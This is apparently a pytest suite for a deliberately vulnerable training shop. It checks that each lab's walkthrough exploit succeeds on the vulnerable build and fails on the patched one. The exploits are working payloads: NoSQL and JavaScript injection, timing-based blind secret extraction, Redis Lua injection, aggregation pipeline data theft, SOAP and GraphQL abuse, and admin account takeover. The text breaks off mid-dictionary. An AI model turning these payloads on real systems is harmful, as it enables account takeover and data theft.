"""Every lab, four checks (PLAN.md §10):

  test_benign[LAB]                the feature works normally in both builds
  test_exploit[LAB-vulnerable]    the walkthrough's exploit solves the lab (validator: solved, by the expected rule)
  test_exploit[LAB-secure]        the same exploit against the patched build fails, the lab stays unsolved and no
                                  target record appears in the secure build's observations
  test_reset[LAB]                 reset gives a new generation, new secrets, an unsolved lab, and keeps progress

The exploits are the payloads the walkthroughs teach; blind labs extract their secret end to end.
"""
from __future__ import annotations

import hashlib
import json
import os
import re
import string
import subprocess
import sys
import time
import xml.etree.ElementTree as ET

import pytest
import yaml

from conftest import ADMIN_EMAIL, AFFILIATE, JORDAN, SELLER, SHOP, V, Shop, csrf_of

from nexamart2_validator.labs import LAB_IDS

LABS_DIR = os.environ.get("NEXAMART2_LABS_DIR", "/srv/labs")

NEW_ADMIN_PW = "Takeover-Pass-2026!"
CODE_ALPHABET = sorted("ABCDEFGHJKLMNPQRSTUVWXYZ23456789")


def bisect(oracle_in, alphabet):
    """Find the member of `alphabet` for which oracle_in(subset) is true, halving each time."""
    cands = list(alphabet)
    while len(cands) > 1:
        half = cands[: len(cands) // 2]
        cands = half if oracle_in(half) else cands[len(cands) // 2:]
    return cands[0] if cands and oracle_in(cands) else None


def regex_class(chars):
    return "[" + "".join(re.escape(c) for c in chars) + "]"


def add_to_cart(c, sku="HOM-001"):
    r = c.form("/cart/add", {"sku": sku, "qty": "1"}, page="/cart")
    assert r.status_code == 200


def checkout(c, **extra):
    return c.form("/checkout", extra, page="/checkout")


# ====================================================================================================== exploits
def x_opr01(c, f, mode):
    r = c.page("/orders/track", params={"order": f["target_order"], "email[$ne]": "x"})
    if mode == "vulnerable":
        assert r.status_code == 200 and f"Order {f['target_order']}" in r.text
    else:
        assert r.status_code == 404


def x_opr02(c, f, mode):
    c.login(*JORDAN)
    add_to_cart(c)
    seen = []
    for _ in range(12):
        # code[$ne]=x first; then exclude every code the shop has already applied with code[$nin][]=...
        data = [("code[$nin][]", s) for s in seen] or [("code[$ne]", "x")]
        token = csrf_of(c.page("/cart").text)
        r = c.post(SHOP + "/cart/coupon", data=data + [("_csrf", token)], timeout=30)
        m = re.search(r"([A-Z0-9-]{4,32}) applied: ", r.text)
        if not m:
            break
        code = m.group(1)
        if code.startswith("NM2STAFF-"):
            break
        seen.append(code)
        c.form("/cart/coupon/remove", {}, page="/cart")
    r = checkout(c)
    if mode == "vulnerable":
        assert "NM2STAFF-" in r.text or "You saved" in r.text
    else:
        assert "NM2STAFF-" not in r.text


def x_opr03(c, f, mode):
    c.staff_login("sam.ortiz", "Support-Desk-2026")
    r = c.page("/admin/customers", params={"filter[region][$ne]": "EU", "filter[name.last]": "Ellison-Vance"})
    if mode == "vulnerable":
        assert "Ellison-Vance" in r.text and "KEY" in r.text
    else:
        assert "Ellison-Vance" not in r.text and "Check the filters" in r.text


def x_auth01(c, f, mode):
    c.form("/account/login/code/request", {"email": ADMIN_EMAIL}, page="/account/login")
    r = c.form("/account/login/code", {"email": ADMIN_EMAIL, "code[$ne]": "000000"}, page="/account/login?mode=code")
    if mode == "vulnerable":
        assert r.url.endswith("/admin") and "Dashboard" in r.text
    else:
        assert r.status_code == 401


def x_auth02(c, f, mode):
    seen, team = [], None
    for _ in range(16):
        body = {"username": {"$nin": seen} if seen else {"$regex": "^"}, "passwordDigest": {"$ne": ""}}
        r = c.api("/api/staff/session", body)
        if r.status_code != 200:
            break
        d = r.json()
        team = d["team"]
        if team == "Finance":
            break
        seen.append(d["username"])
    if mode == "vulnerable":
        assert team == "Finance"
    else:
        assert r.status_code == 401


def x_auth03(c, f, mode):
    c.form("/account/recover", {"email": ADMIN_EMAIL}, page="/account/recover")
    r = c.api("/api/account/recovery/complete", {"email": ADMIN_EMAIL, "token": {"$ne": None}, "newPassword": NEW_ADMIN_PW})
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        c.login(ADMIN_EMAIL, NEW_ADMIN_PW)
    else:
        assert r.status_code == 400
        r = c.form("/account/login", {"email": ADMIN_EMAIL, "password": NEW_ADMIN_PW}, page="/account/login")
        assert r.status_code == 401


def x_bool01(c, f, mode):
    def oracle(pattern):
        r = c.form("/giftcards/balance", {"code[$regex]": pattern}, page="/giftcards")
        return "This card has a balance" in r.text

    if mode == "secure":
        assert not oracle("^NM2C-")
        return
    assert oracle("^NM2C-") and not oracle("^NM2Z-")
    code = "NM2C-"
    for pos in range(12):
        ch = bisect(lambda sub: oracle("^" + re.escape(code) + regex_class(sub)), CODE_ALPHABET)
        assert ch, f"no character at position {pos}"
        code += ch + ("-" if pos in (3, 7) else "")
    c.login(*JORDAN)
    add_to_cart(c)
    r = checkout(c, giftCard=code)
    assert "Gift card" in r.text and "Thank you" in r.text


def x_bool02(c, f, mode):
    def oracle(cond):
        email = f"x' || (this.username == 'mara.quinn' && {cond}) || 'a' == 'b"
        d = c.page("/api/account/email-available", params={"email": email}).json()
        return d.get("available") is False and "error" not in d

    if mode == "secure":
        a = c.page("/api/account/email-available", params={"email": "x' || (this.pos.pin.charAt(0) == '0') || 'a' == 'b"}).json()
        b = c.page("/api/account/email-available", params={"email": "x' || (this.pos.pin.charAt(0) != '0') || 'a' == 'b"}).json()
        assert a == b and "error" in a
        return
    assert oracle("true") and not oracle("false")
    pin = ""
    for i in range(6):
        digit = bisect(lambda sub: oracle(f"'{''.join(sub)}'.indexOf(this.pos.pin.charAt({i})) >= 0"), list("0123456789"))
        pin += digit
    r = c.form("/store/pos", {"username": "mara.quinn", "pin": pin}, page="/store/pos")
    assert "till open" in r.text


def x_blind01(c, f, mode):
    c.form("/account/recover", {"email": ADMIN_EMAIL}, page="/account/recover")

    def oracle(pattern):
        return c.api("/api/account/recovery/verify", {"token": {"$regex": pattern}}).status_code == 204

    if mode == "secure":
        assert not oracle("^")
        return
    assert oracle("^") and not oracle("^#")
    alphabet = sorted(string.ascii_lowercase + string.digits)
    token = ""
    for _ in range(20):
        token += bisect(lambda sub: oracle("^" + token + regex_class(sub)), alphabet)
    assert oracle("^" + token + "$")
    r = c.api("/api/account/recovery/complete", {"email": ADMIN_EMAIL, "token": token, "newPassword": NEW_ADMIN_PW})
    assert r.status_code == 200, r.text
    c.login(ADMIN_EMAIL, NEW_ADMIN_PW)


def x_blind02(c, f, mode):
    c.login(*JORDAN)
    order = f["licence_order"]

    def timed(cond, sleep_ms=700):
        q = f"x') >= 0 || (this.orderNumber == '{order}' && {cond} && sleep({sleep_ms})) || ('a"
        t = time.time()
        r = c.page("/account/orders", params={"q": q})
        assert r.status_code == 200
        return time.time() - t

    base = min(timed("false") for _ in range(3))
    if mode == "secure":
        assert timed("true", 1500) < base + 0.45
        return
    assert timed("true") > base + 0.45
    key = ""
    positions = [4, 5, 6, 7, 9, 10, 11, 12, 14, 15, 16, 17]
    for pos in positions:
        def is_in(sub, pos=pos):
            return timed(f"'{''.join(sub)}'.indexOf(this.fulfilment.licenseKeys[0].charAt({pos})) >= 0") > base + 0.45
        key += bisect(is_in, CODE_ALPHABET)
    licence = f"NXS-{key[0:4]}-{key[4:8]}-{key[8:12]}"
    r = c.form("/account/licenses/activate", {"key": licence}, page="/account/licenses")
    assert "Licence activated" in r.text


def x_api01(c, f, mode):
    r = c.api("/api/products/search", {"q": "", "filters": {"status": "upcoming"}})
    if mode == "vulnerable":
        items = r.json()["items"]
        assert items and all(i["status"] == "upcoming" for i in items)
    else:
        assert r.status_code == 400


def x_api02(c, f, mode):
    c.login(*JORDAN)
    r = c.api("/api/orders", {"filter": {"customerId": {"$ne": None}, "billing.name": "Dalia Ferreira"}})
    if mode == "vulnerable":
        orders = r.json()["orders"]
        assert orders and all(o["name"] == "Dalia Ferreira" for o in orders)
    else:
        assert r.status_code == 400


def x_agg01(c, f, mode):
    c.login(*AFFILIATE)
    r = c.api("/api/partners/commissions/report", {"filter": {"affiliateId": {"$exists": True}, "status": "approved"}, "groupBy": "period"})
    if mode == "vulnerable":
        assert r.status_code == 200 and r.json()["total"] > 1000
    else:
        assert r.status_code == 400
    c.form("/partners/payouts", {}, page="/partners/commissions")


def x_agg02(c, f, mode):
    c.staff_login("lee.nakamura", "Flagship-Store-2026")
    r = c.page("/admin/reports/sales", params={"groupBy": "$ROOT", "from": "2026-06-01", "to": "2026-12-01"})
    if mode == "vulnerable":
        assert "unitCostCents" in r.text and "Aurora X2 Espresso Machine" in r.text
    else:
        assert "unitCostCents" not in r.text and "could not be produced" in r.text


def x_agg03(c, f, mode):
    c.staff_login("noor.haddad", "Insights-2026")
    stage = {"$unionWith": {"coll": "users", "pipeline": [{"$match": {"roles": "administrator"}},
                                                          {"$project": {"username": 1, "email": 1, "apiKeys": 1}}]}}
    r = c.api("/api/analytics/query", {"dataset": "orders", "metric": "revenue", "period": "90d", "stages": [stage]})
    if mode == "vulnerable":
        rows = r.json()["rows"]
        assert any(row.get("username") == "administrator" for row in rows)
    else:
        assert r.status_code == 400


def x_sec01(c, f, mode):
    c.login(*JORDAN)
    c.form("/account/saved-searches", {"name": "Lamps", "q": "x') >= 0 || this.status == 'upcoming' || ('a",
                                       "categoryId": "home", "alert": "on"}, page="/account/saved-searches")
    r = c.form("/account/alerts/run", {}, page="/account/alerts")
    if mode == "vulnerable":
        assert "Coming soon" in r.text
    else:
        assert "Coming soon" not in r.text


def x_sec02(c, f, mode):
    c.login(*JORDAN)
    c.form("/account/profile/preferences", {"favouriteCategory": "kitchen",
                                            "favouriteBrand": '", "audience": "trade", "brand": {"$ne": ""}, "status": "published'},
           page="/account/profile")
    r = c.page("/dashboard")
    trade = ("Espresso Cups, trade pack of 48", "Commercial Burr Grinder K10")
    if mode == "vulnerable":
        assert any(t in r.text for t in trade)
    else:
        assert not any(t in r.text for t in trade)


def x_mdb01(c, f, mode):
    c.login(*SELLER)
    r = c.api("/api/customers/search", {"email": {"$ne": ""}, "accountNumber": {"$ne": ""}})
    assert r.status_code in (200, 400) and not r.json().get("verified")
    raw = json.dumps({"email": "margaret.ellison-vance@example.org",
                      "accountNumber": {"$regularExpression": {"pattern": ".*", "options": ""}}})
    r = c.post(SHOP + "/api/customers/search", data=raw, headers={"Content-Type": "application/json"}, timeout=30)
    if mode == "vulnerable":
        d = r.json()
        assert d["verified"] and d["buyer"]["name"] == "Margaret Ellison-Vance"
    else:
        assert r.status_code == 400


def x_red01(c, f, mode):
    r = c.page("/search/suggest", params={"q": "la", "category": "home} | @status:{upcoming"})
    s = r.json()["suggestions"]
    if mode == "vulnerable":
        assert any(x["status"] == "upcoming" for x in s)
    else:
        assert not any(x.get("status") == "upcoming" for x in s)


def x_red02(c, f, mode):
    c.login(*JORDAN)
    ref = f["learner_ref"]
    probe = "1 do return {1, table.concat(redis.call('SCAN', '0', 'MATCH', 'nm2:red02:*', 'COUNT', '1000')[2], ' ')} end"
    r = c.form("/drops/aurora-x2-launch/reserve", {"sku": "AX2-LTD", "qty": probe}, page="/drops/aurora-x2-launch")
    key = f"nm2:red02:drop:aurora-x2-launch:reservations:AX2-LTD"
    if mode == "vulnerable":
        assert key in r.text
        payload = f"1 redis.call('HSET', '{key}', '{ref}', '1') do return {{1, 0}} end"
        r = c.form("/drops/aurora-x2-launch/reserve", {"sku": "AX2-LTD", "qty": payload}, page="/drops/aurora-x2-launch")
        assert "Reserved!" in r.text
    else:
        assert "You can reserve one or two" in r.text
        r = c.form("/drops/aurora-x2-launch/reserve", {"sku": "AX2-LTD", "qty": "1"}, page="/drops/aurora-x2-launch")
        assert "sold out" in r.text


def x_cdb01(c, f, mode):
    c.login(*SELLER)
    r = c.api("/seller/api/payouts/search", {"selector": {"seller_id": {"$gt": None}},
                                              "fields": ["_id", "seller_id", "seller_name", "amount", "bank_last4"]})
    if mode == "vulnerable":
        sellers = {p["seller_id"] for p in r.json()["payouts"]}
        assert len(sellers) > 1
        r = c.api("/seller/api/payouts/search", {"selector": {"seller_id": "S-1187"}})
        assert all(p["_id"].startswith("S-1187:") for p in r.json()["payouts"]) and r.json()["payouts"]
    else:
        assert r.status_code == 400


def x_cdb02(c, f, mode):
    c.login(*SELLER)
    r = c.page("/seller/statements", params={"from": '2026-01"]&startkey=["', "to": '2026-06"]&endkey=[{},"'})
    if mode == "vulnerable":
        assert "Northwind Pottery" in r.text and "Copperleaf Home" in r.text
    else:
        assert "Northwind Pottery" not in r.text and "valid period" in r.text


# ---------------------------------------------------------------------------------------------- API labs: REST
REPAIR_HEADERS = {"X-Requested-With": "XMLHttpRequest"}
MARGARET_EMAIL = "margaret.ellison-vance@example.org"
JORDAN_CASE = "RC-300106"
JORDAN_COMPANY = "Blake & Moss Studio"


def b64url(obj) -> str:
    import base64
    return base64.urlsafe_b64encode(json.dumps(obj).encode()).decode().rstrip("=")


def un_b64url(text: str):
    import base64
    return json.loads(base64.urlsafe_b64decode(text + "=" * (-len(text) % 4)))


def x_rest01(c, f, mode):
    r = c.api("/api/v2/pickups/lookup", {"store": "S-01", "code": {"$gt": 0}})
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        assert r.json()["pickup"]["customer"] != "Jordan Blake" and r.json()["pickup"]["store"] == "S-01"
    else:
        assert r.status_code == 400


def x_rest02(c, f, mode):
    assert c.page("/api/v2/products", params={"category": "kitchen"}).status_code == 200
    r = c.page("/api/v1/products", params={"filter": json.dumps({"audience": "trade"})})
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        products = r.json()["products"]
        assert products and all(p["audience"] == "trade" for p in products)
    else:
        assert r.status_code == 410


def x_rest03(c, f, mode):
    probe = c.api("/api/v2/repairs/lookup", {"caseNumber": {"$ne": "x"}, "email": MARGARET_EMAIL})
    assert probe.status_code == 400  # the JSON body is checked in both builds
    r = c.post(SHOP + "/api/v2/repairs/lookup", data={"caseNumber[$ne]": "x", "email": MARGARET_EMAIL},
               headers=REPAIR_HEADERS, timeout=30)
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        assert r.json()["repair"]["customer"] == "Margaret Ellison-Vance"
    else:
        assert r.status_code == 400


def x_rest04(c, f, mode):
    assert c.page("/api/v2/products/HOM-001", params={"fields": "name,supplier"}).status_code == 400
    r = c.page("/api/v2/products/HOM-001", params={"fields[name]": "1", "fields[cost]": "$supplier.unitCostCents"})
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        product = r.json()["product"]
        assert isinstance(product["cost"], int) and product["name"]
    else:
        assert r.status_code == 400


def x_rest05(c, f, mode):
    c.login(*JORDAN)
    plain = c.request("PATCH", SHOP + "/api/v2/me/billing-profile", json={"company": "x"}, timeout=30)
    assert plain.status_code == 405
    r = c.post(SHOP + "/api/v2/me/billing-profile", json={"company": {"$ne": JORDAN_COMPANY}},
               headers={"X-HTTP-Method-Override": "PATCH"}, timeout=30)
    invoices = c.page("/api/v2/me/invoices")
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        companies = {i["company"] for i in invoices.json()["invoices"]}
        assert companies and JORDAN_COMPANY not in companies
    else:
        assert r.status_code == 400
        assert {i["company"] for i in invoices.json()["invoices"]} == {JORDAN_COMPANY}


def x_rest06(c, f, mode):
    assert c.page("/api/v2/waitlists/UPC-LAP").status_code == 403
    r = c.page("/api/v2/waitlists/UPC-LA*")
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        assert any(e.get("email") for e in r.json()["entries"])
    else:
        assert r.status_code == 400


def x_rest07(c, f, mode):
    c.login(*JORDAN)

    def batch(codes):
        reqs = [{"id": str(i), "method": "POST", "path": "/coupons/validate", "body": {"code": {"$regex": "^" + re.escape(x)}}}
                for i, x in enumerate(codes)]
        r = c.api("/api/v2/batch", {"requests": reqs})
        assert r.status_code == 200, r.text
        return r.json()["responses"]

    if mode == "secure":
        out = batch(["NM2STAFF-"])
        assert out[0]["status"] == 400
        return
    assert batch(["NM2STAFF-"])[0]["body"]["valid"] is True
    code = "NM2STAFF-"
    for _ in range(6):
        out = batch([code + ch for ch in CODE_ALPHABET])
        hits = [CODE_ALPHABET[int(x["id"])] for x in out if x["body"].get("valid")]
        assert len(hits) == 1, out
        code += hits[0]
    r = c.api("/api/v2/coupons/validate", {"code": code})
    assert r.status_code == 200 and r.json()["valid"] is True


def x_rest08(c, f, mode):
    c.login(*SELLER)
    first = c.page("/api/v2/seller/payouts").json()
    assert first["next"] and all(p["_id"].startswith("S-1043:") for p in first["payouts"])
    if mode == "vulnerable":
        state = un_b64url(first["next"])
        assert state["selector"]["seller_id"] == "S-1043"
        state["selector"]["seller_id"] = "S-1187"
        state.pop("bookmark", None)
        r = c.page("/api/v2/seller/payouts", params={"cursor": b64url(state)})
        assert r.status_code == 200, r.text
        assert r.json()["payouts"] and all(p["_id"].startswith("S-1187:") for p in r.json()["payouts"])
    else:
        forged = {"selector": {"type": "payout", "seller_id": "S-1187"}}
        assert c.page("/api/v2/seller/payouts", params={"cursor": b64url(forged)}).status_code == 400


def x_rest09(c, f, mode):
    c.login(*JORDAN)
    spec = c.page("/api/v2/openapi.internal.json").json()
    assert "/internal/licences/verify" in spec["paths"]
    assert "/internal/licences/verify" not in c.page("/api/v2/openapi.json").json()["paths"]
    order = f["licence_order"]

    def oracle(pattern):
        return c.api("/api/v2/internal/licences/verify", {"orderNumber": order, "key": {"$regex": pattern}}).status_code == 204

    if mode == "secure":
        r = c.api("/api/v2/internal/licences/verify", {"orderNumber": order, "key": {"$regex": "^NXS-"}})
        assert r.status_code == 400
        return
    assert oracle("^NXS-") and not oracle("^NXZ-")
    key = "NXS-"
    for pos in range(12):
        key += bisect(lambda sub: oracle("^" + re.escape(key) + regex_class(sub)), CODE_ALPHABET)
        if pos in (3, 7):
            key += "-"
    r = c.api("/api/v2/internal/licences/verify", {"orderNumber": order, "key": key})
    assert r.status_code == 204


# ------------------------------------------------------------------ SOAP: the partner fulfilment service
SOAP_PATH = "/soap/FulfilmentService"
SVC = "urn:nexamart2:fulfilment:2019"
SWIFT = ("swiftship", "Swiftship-2026")
ERP = ("copperleaf-erp", "Copperleaf-ERP-2026")
PASSWORD_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"


def ws_token(user, password, password_attrs=""):
    return ('<wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">'
            f'<wsse:UsernameToken><wsse:Username>{user}</wsse:Username>'
            f'<wsse:Password Type="{PASSWORD_TEXT}"{password_attrs}>{password}</wsse:Password></wsse:UsernameToken></wsse:Security>')


def soap(c, op, body="", creds=SWIFT, version="1.1", action=None, token=None, ns=None, path=None):
    """One SOAP call as the walkthroughs write it: the operation in the service namespace, a UsernameToken."""
    ns, path = ns or SVC, path or SOAP_PATH
    env = "http://www.w3.org/2003/05/soap-envelope" if version == "1.2" else "http://schemas.xmlsoap.org/soap/envelope/"
    xml = (f'<?xml version="1.0" encoding="UTF-8"?>\n<soap:Envelope xmlns:soap="{env}" '
           'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">'
           f'<soap:Header>{token or ws_token(*creds)}</soap:Header>'
           f'<soap:Body><{op} xmlns="{ns}">{body}</{op}></soap:Body></soap:Envelope>')
    act = f"{ns}#{action or op}"
    headers = ({"Content-Type": f'application/soap+xml; charset=utf-8; action="{act}"'} if version == "1.2"
               else {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{act}"'})
    return c.post(SHOP + path, data=xml.encode(), headers=headers, timeout=30)


def xml_items(r, tag):
    """The elements called `tag` in a SOAP response, each as {child: text}."""
    root = ET.fromstring(r.content)
    return [{ch.tag.split("}")[-1]: (ch.text or "").strip() for ch in el}
            for el in root.iter() if el.tag.split("}")[-1] == tag]


def fault_of(r):
    root = ET.fromstring(r.content)
    texts = [el.text or "" for el in root.iter() if el.tag.split("}")[-1] in ("faultstring", "Text")]
    return texts[0] if texts else None


def x_soap01(c, f, mode):
    r = soap(c, "FindShipments", '<criteria><carrier op="ne">SWIFT</carrier></criteria>')
    if mode == "secure":
        assert r.status_code == 500 and "your own shipments" in fault_of(r), r.text
        return
    assert r.status_code == 200, r.text
    assert {s["carrier"] for s in xml_items(r, "shipment")} - {"SWIFT"}


def x_soap02(c, f, mode):
    token = ws_token("nm2-ops", "x", ' op="ne"')
    r = soap(c, "FindShipments", "<criteria/>", token=token)
    if mode == "secure":
        assert r.status_code == 500 and "not accepted" in fault_of(r), r.text
        return
    assert r.status_code == 200, r.text


def x_soap03(c, f, mode):
    body = '<trackingNumber op="ne">x</trackingNumber><recipient>Margaret Ellison-Vance</recipient>'
    r = soap(c, "TrackShipment", body, action="TrackShipmentV1")
    if mode == "secure":
        assert r.status_code == 500 and "withdrawn" in fault_of(r), r.text
        return
    assert r.status_code == 200, r.text
    assert xml_items(r, "recipient")[0]["name"] == "Margaret Ellison-Vance"


def x_soap04(c, f, mode):
    plain = soap(c, "GetBrandFeed", "<brand>Optiq} | @status:{upcoming</brand>")
    encoded = soap(c, "GetBrandFeed", "<brand>Optiq&#x7D; &#x7C; &#x40;status:&#x7B;upcoming</brand>")
    if mode == "secure":
        assert plain.status_code == 200 and encoded.status_code == 200
        assert not [p for p in xml_items(encoded, "product") if p["status"] != "published"]
        return
    assert plain.status_code == 500 and "not allowed" in fault_of(plain), plain.text
    assert encoded.status_code == 200, encoded.text
    assert any(p["status"] == "upcoming" for p in xml_items(encoded, "product"))


def x_soap05(c, f, mode):
    rule = '<rule><name>Everything but EU</name><match><region op="ne">EU</region></match><dock>3</dock></rule>'
    r = soap(c, "SetRoutingRule", rule)
    assert r.status_code == 200, r.text
    r = soap(c, "GetPickList")
    assert r.status_code == 200, r.text
    regions = {o["region"] for o in xml_items(r, "order")}
    if mode == "secure":
        assert regions <= {"EU"}
        return
    assert "KEY" in regions


def x_soap06(c, f, mode):
    stages = ("<stages><stage><type>group</type><field>region</field></stage>"
              "<stage><type>unionWith</type><value>partners</value></stage></stages>")
    r = soap(c, "RunCarrierReport", stages)
    if mode == "secure":
        assert r.status_code == 500 and "group, sort or limit" in fault_of(r), r.text
        return
    assert r.status_code == 200, r.text
    assert "nm2-ops" in {row.get("username") for row in xml_items(r, "row")}


def x_soap07(c, f, mode):
    r = soap(c, "FindShipments", "<criteria><status>out for delivery</status></criteria>")
    found = xml_items(r, "shipment")
    assert [s["trackingNumber"] for s in found] == [f["pin_tracking"]], r.text
    tn = f["pin_tracking"]

    def oracle(sub):
        digits = "".join(f"<item>{d}</item>" for d in sub)
        pin = ('<pin op="cond"><if op="in"><item op="substrCP"><item>$delivery.pin</item>'
               f'<item xsi:type="xsd:int">{pos}</item><item xsi:type="xsd:int">1</item></item><item>{digits}</item></if>'
               '<then op="toInt">$carrier</then><else xsi:type="xsd:boolean">false</else></pin>')
        out = soap(c, "ConfirmDelivery", f"<trackingNumber>{tn}</trackingNumber>{pin}")
        assert out.status_code in (200, 500), out.text
        return out.status_code == 500

    pos = 0
    if mode == "secure":
        out = soap(c, "ConfirmDelivery", f"<trackingNumber>{tn}</trackingNumber><pin op=\"ne\">x</pin>")
        assert out.status_code == 500 and "pin" in fault_of(out)
        assert oracle("0123456789") == oracle("x")  # a structured PIN is refused whatever it asks: no oracle
        return
    assert oracle("0123456789") and not oracle("x")
    pin = ""
    for pos in range(6):
        pin += bisect(oracle, "0123456789")
    r = soap(c, "ConfirmDelivery", f"<trackingNumber>{tn}</trackingNumber><pin>{pin}</pin>")
    assert r.status_code == 200, r.text
    r = soap(c, "TrackShipment", f"<trackingNumber>{tn}</trackingNumber>")
    assert xml_items(r, "shipment")[0]["status"] == "delivered", r.text


def x_soap08(c, f, mode):
    r = soap(c, "GetSettlements", "<criteria><sellerId>S-1187</sellerId></criteria>", creds=ERP, version="1.2")
    assert r.status_code == 400 and "your own settlements" in fault_of(r), r.text
    body = '<criteria><sellerId op="gt" xsi:nil="true"/><period>2026-06</period></criteria>'
    r = soap(c, "GetSettlements", body, creds=ERP, version="1.2")
    if mode == "secure":
        assert r.status_code == 400 and "your own settlements" in fault_of(r), r.text
        return
    assert r.status_code == 200, r.text
    assert "S-1187" in {s["sellerId"] for s in xml_items(r, "statement")}



# ------------------------------------------------------------------ GraphQL: the marketplace API
JORDAN_DEVICE_TOKEN = "dt_" + hashlib.sha1(b"nexamart2:jordan:pixel-9").hexdigest()
TRADE_RANGE = "0 +inf] | @audience:{trade} @price:[0 +inf"


def gql(c, query, variables=None, path="/graphql"):
    r = c.post(SHOP + path, json={"query": query, "variables": variables or {}}, timeout=30)
    assert r.status_code == 200, r.text
    return r.json()


def gql_batch(c, ops):
    r = c.post(SHOP + "/graphql", json=ops, timeout=60)
    assert r.status_code == 200, r.text
    return r.json()


def messages(out):
    return " ".join(e["message"] for e in out.get("errors", []))


def x_gql01(c, f, mode):
    schema = gql(c, '{ __type(name: "Query") { fields { name args { name type { name } } } } }')
    args = {a["name"] for fl in schema["data"]["__type"]["fields"] if fl["name"] == "products" for a in fl["args"]}
    assert "where" in args
    out = gql(c, '{ products(where: {status: "upcoming"}, first: 20) { sku name } }')
    if mode == "secure":
        assert "where takes brand and maxPrice" in messages(out), out
        return
    skus = [p["sku"] for p in out["data"]["products"]]
    assert skus and all(s.startswith("UPC-") for s in skus), out


LISTINGS_Q = "query($f: JSON) { listings(filter: $f, first: 50) { id seller title status } }"


def x_gql02(c, f, mode):
    plain = gql(c, LISTINGS_Q, {"f": {"status": "draft"}})
    assert "errors" in plain
    out = gql(c, LISTINGS_Q, {"f": {"status": {"$ne": "live"}}})
    if mode == "secure":
        assert "filter takes category and seller" in messages(out), out
        return
    found = out["data"]["listings"]
    assert found and {x["status"] for x in found} == {"draft"}, out


def x_gql03(c, f, mode):
    def ask(prefixes):
        decl = ", ".join(f"$c{i}: JSON!" for i in range(len(prefixes)))
        body = " ".join(f"c{i}: priceListAccess(code: $c{i}) {{ valid }}" for i in range(len(prefixes)))
        out = gql(c, f"query({decl}) {{ {body} }}", {f"c{i}": {"$regex": "^" + re.escape(p)} for i, p in enumerate(prefixes)})
        assert "data" in out and out["data"], out
        return [out["data"][f"c{i}"]["valid"] for i in range(len(prefixes))]

    if mode == "secure":
        assert ask(["TPL-"]) == [False]
        return
    code = "TPL-"
    for _ in range(6):
        hits = [ch for ch, ok in zip(CODE_ALPHABET, ask([code + ch for ch in CODE_ALPHABET])) if ok]
        assert len(hits) == 1, hits
        code += hits[0]
    out = gql(c, "query($c: JSON!) { priceListAccess(code: $c) { valid name discountPct } }", {"c": code})
    assert out["data"]["priceListAccess"] == {"valid": True, "name": "Trade price list 2027", "discountPct": 18}, out


APP_SEARCH = "query($t: String!, $r: String) { search(text: $t, priceRange: $r, first: 50) { sku name status } }"


def x_gql04(c, f, mode):
    intro = gql(c, "{ __schema { queryType { name } } }", path="/graphql/app")
    assert "introspection" in messages(intro).lower(), intro
    hint = gql(c, '{ search(text: "lamp", price_range: "10 50") { sku } }', path="/graphql/app")
    assert 'Did you mean "priceRange"?' in messages(hint), hint
    out = gql(c, APP_SEARCH, {"t": "lamp", "r": TRADE_RANGE}, path="/graphql/app")
    if mode == "secure":
        assert "priceRange is two whole numbers" in messages(out), out
        return
    assert out["data"]["search"], out


DEVICE_SIGN_IN = "mutation($in: DeviceSignInInput!) { signInWithDevice(input: $in) { ok name } }"


def x_gql05(c, f, mode):
    out = gql(c, DEVICE_SIGN_IN, {"in": {"email": f["admin_email"], "deviceToken": {"$ne": ""}}})
    if mode == "secure":
        assert "deviceToken is not valid" in messages(out), out
        return
    assert out["data"]["signInWithDevice"]["ok"] is True, out
    assert c.cookies.get("nexamart2_sid")


SAVE_VIEW = "mutation($f: JSON!) { saveStatementView(name: \"June, all sellers\", filter: $f) { id name } }"
VIEWS = "{ me { statementViews { name statements { id seller period } } } }"


def x_gql06(c, f, mode):
    c.login(*SELLER)
    out = gql(c, SAVE_VIEW, {"f": {"seller_id": "S-1187"}})
    assert "errors" in out, out
    out = gql(c, SAVE_VIEW, {"f": {"seller_id": {"$gt": None}, "period": "2026-06"}})
    if mode == "secure":
        assert "filter takes period" in messages(out), out
        return
    assert out["data"]["saveStatementView"]["id"], out
    views = gql(c, VIEWS)["data"]["me"]["statementViews"]
    assert any(s["id"].startswith("S-1187:") for s in views[0]["statements"]), views


RELATED_USERS = ('{ product(sku: "HOM-001") { name related(first: 10, options: {from: "users", localField: "none", '
                 'foreignField: "none", pipeline: []}) { id name } } }')


def x_gql07(c, f, mode):
    out = gql(c, RELATED_USERS)
    if mode == "secure":
        assert "options takes sameBrand" in messages(out), out
        return
    rows = out["data"]["product"]["related"]
    assert len(rows) == 10 and "String cannot represent value" in messages(out), out


EARLY = "query($c: String!) { earlyAccess(code: $c) }"


def x_gql08(c, f, mode):
    def batch(codes):
        out = gql_batch(c, [{"query": EARLY, "variables": {"c": code}} for code in codes])
        assert all("data" in o for o in out), out
        return [o["data"]["earlyAccess"] for o in out]

    aliases = gql(c, '{ a: earlyAccess(code: "A*") b: earlyAccess(code: "B*") }')
    assert "once per operation" in messages(aliases), aliases
    if mode == "secure":
        assert batch(["*", "??????"]) == [False, False]
        return
    assert batch(["*"]) == [True]
    code = ""
    for _ in range(6):
        hits = [ch for ch, ok in zip(CODE_ALPHABET, batch([code + ch + "*" for ch in CODE_ALPHABET])) if ok]
        assert len(hits) == 1, hits
        code += hits[0]
    assert batch([code]) == [True]


EXPLOITS = {
    "OPR-01": x_opr01, "OPR-02": x_opr02, "OPR-03": x_opr03, "AUTH-01": x_auth01, "AUTH-02": x_auth02,
    "AUTH-03": x_auth03, "BOOL-01": x_bool01, "BOOL-02": x_bool02, "BLIND-01": x_blind01, "BLIND-02": x_blind02,
    "API-01": x_api01, "API-02": x_api02, "AGG-01": x_agg01, "AGG-02": x_agg02, "AGG-03": x_agg03,
